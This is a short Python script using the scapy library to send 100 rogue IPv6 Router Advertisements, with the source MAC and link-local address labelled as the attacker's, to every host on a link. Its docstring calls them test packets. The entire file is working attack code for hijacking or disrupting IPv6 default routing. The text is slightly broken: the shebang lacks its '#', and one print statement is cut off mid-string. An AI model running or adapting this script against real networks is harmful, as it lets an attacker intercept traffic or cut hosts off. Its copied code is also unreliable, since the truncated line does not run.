!/usr/bin/env python3
"""Send multiple test Router Advertisements with a 10-second router lifetime."""

from scapy.all import Ether, IPv6, ICMPv6ND_RA, ICMPv6NDOptSrcLLAddr, sendp
import time

IFACE = "eth0"
ATTACKER_MAC = "08:00:27:c5:f6:c6"
ATTACKER_LINK_LOCAL = "fe80::3bbd:21b9:a28d:5be0"
PACKETS_TO_SEND = 100
DELAY_BETWEEN_PACKETS = 0.1  # seconds

packet = (
    Ether(src=ATTACKER_MAC, dst="33:33:00:00:00:01")
    / IPv6(src=ATTACKER_LINK_LOCAL, dst="ff02::1", hlim=255)
    / ICMPv6ND_RA(routerlifetime=10)
    / ICMPv6NDOptSrcLLAddr(lladdr=ATTACKER_MAC)
)

if __name__ == "__main__":
    print(f"[*] Sending {PACKETS_TO_SEND} Router Advertisements (10-second lifetime) wi>
    for i in range(PACKETS_TO_SEND):
        sendp(packet, iface=IFACE, verbose=False)
        print(f"[+] Packet {i+1} sent")
        time.sleep(DELAY_BETWEEN_PACKETS)
    print("[*] Done")
